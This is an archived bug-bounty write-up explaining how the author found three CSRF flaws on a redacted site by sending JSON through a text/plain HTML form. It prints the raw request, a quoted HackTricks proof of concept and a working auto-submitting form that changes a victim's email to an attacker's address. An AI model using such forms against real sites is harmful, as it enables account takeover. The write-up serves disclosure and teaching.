# How I found 3 CSRFs on a Public Program

- **Source URL:** https://medium.com/@shellreaper/how-i-found-3-csrfs-on-a-public-program-e9b9ff52c1a0?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250927151844/https://medium.com/@shellreaper/how-i-found-3-csrfs-on-a-public-program-e9b9ff52c1a0
- **Fetched:** 2026-12-13
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/8755 (id 8755)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# How I found 3 CSRFs on a Public Program

Hello, this is shellreaper again and I’m walking you through 3 CSRFs I found on a public program using the same technique , but on different features.

we’re going to use redacted.com instead of the program’s domain to follow disclosure standards .

## **Finding the vulnerability :**

I was testing the profile section desperately as I was testing on the program’s main domain which felt too much secure . and on editing the email address feature first thing pops onto my mind is CSRF(Cross-Site Request Forgery) . as the request’s body was json I tried ajax , fetch requests but the CORS headers were missing which didn’t allow me to send CORS requests . so I almost give up till I notice something in the headers . which was :

`Content-Type: text/plain charset=utf-8`
The whole original request was :

```
POST /static/spa/redacted-account-ui/update-account-data?userId=***** HTTP/2
Host: www.redacted.com
Cookie: ******
Sec-Ch-Ua: "Chromium";v="131", "Not_A Brand";v="24"
Content-Type: text/plain;charset=UTF-8
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Origin: https://www.redacted.com
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://www.redacted.com/app/account/profile
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=1, i
{"email":"shellreaperr@gmail.com"}
```
yes , the server was accepting json body requests as a text/plain content, so I remembered something I saw on hacktricks

[https://book.hacktricks.wiki/en/pentesting-web/csrf-cross-site-request-forgery.html#content-type-change](https://book.hacktricks.wiki/en/pentesting-web/csrf-cross-site-request-forgery.html#content-type-change)

it’s simply a method allows you to send json data in an html form , allowing you to bypass CORS protections .

the PoC in hacktricks was :

```
<html>
  <body>
    <form
      id="form"
      method="post"
      action="https://phpme.be.ax/"
      enctype="text/plain">
      <input
        name='{"garbageeeee":"'
        value='", "yep": "yep yep yep", "url": "https://webhook/"}' />
    </form>
    <script>
      form.submit()
    </script>
  </body>
</html>
```
by setting the enctype to text/plain you can send the json data , as we already know , the server accepts it , so I edited the poc to the following :

```
<html>
<!--- CSRF PoC Made by shellreaper -->
 <head>
        Exploiting CSRF
 </head>
  <body>
    <form id="form" method="post" action="https://www.redacted.net/static/spa/redacted-account-ui/update-account-data?userId=******" enctype="text/plain">
      <input name='{"name":"' value='", "email": "attacker@gmail.com"}'>
    </form>
    <script>
        form.submit();
    </script>
  </body>
</html>
```
I added the name parameter as an alternative to the garbage parameter , which could be updated using the same endpoint so my name would be changed to ‘=’ while my email would be changed to ‘attacker@gmail.com’ 

which after testing worked fine .

so I searched for other CSRFs using the same technique and I found the account deletion feature, changing the number feature were both vulnerable to the same attack

the 3 reports were accepted . and this is was how I found 3 CSRFs on the same program
